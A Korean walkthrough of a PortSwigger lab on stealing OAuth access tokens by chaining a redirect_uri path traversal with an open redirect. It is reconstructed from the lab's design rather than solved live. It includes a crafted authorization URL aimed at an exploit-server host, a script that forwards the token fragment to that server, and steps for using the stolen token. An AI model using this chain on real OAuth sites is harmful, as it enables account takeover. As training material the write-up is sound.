# 오픈 리다이렉트로 OAuth 액세스 토큰 탈취하기

- 원문: [Lab](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

오픈 리다이렉트로 OAuth 액세스 토큰 탈취.

## 풀이

`redirect_uri`는 화이트리스트 검증되지만 `/../` 트래버설로 허용 경로 내 **오픈 리다이렉트**(`/post/next?path=`)를 경유시켜 토큰(fragment)을 공격자에게 보낸다.

1. OAuth 로그인 후 블로그가 `/me`(userinfo)로 로그인함을 확인. `redirect_uri`에 외부 도메인은 막히지만 `/oauth-callback/../` 트래버설은 허용됨을 확인.
2. "Next post"가 `GET /post/next?path=`로 임의 경로/절대 URL로 리다이렉트하는 오픈 리다이렉트임을 확인.
3. 둘을 결합한 악성 URL:

```
https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit&response_type=token&nonce=399721827&scope=openid%20profile%20email
```

4. 익스플로잇 서버 `/exploit`에 fragment를 유출하는 스크립트:

```html
<script>window.location='/?'+document.location.hash.substr(1)</script>
```

5. 피해자를 악성 URL로 보내 access log의 `access_token`을 얻고, `/me`에 Bearer로 넣어 API 키를 제출.

## 포인트

- 허용 경로 내 오픈 리다이렉트를 트래버설로 끼워, 토큰 fragment를 공격자 서버로 전달.
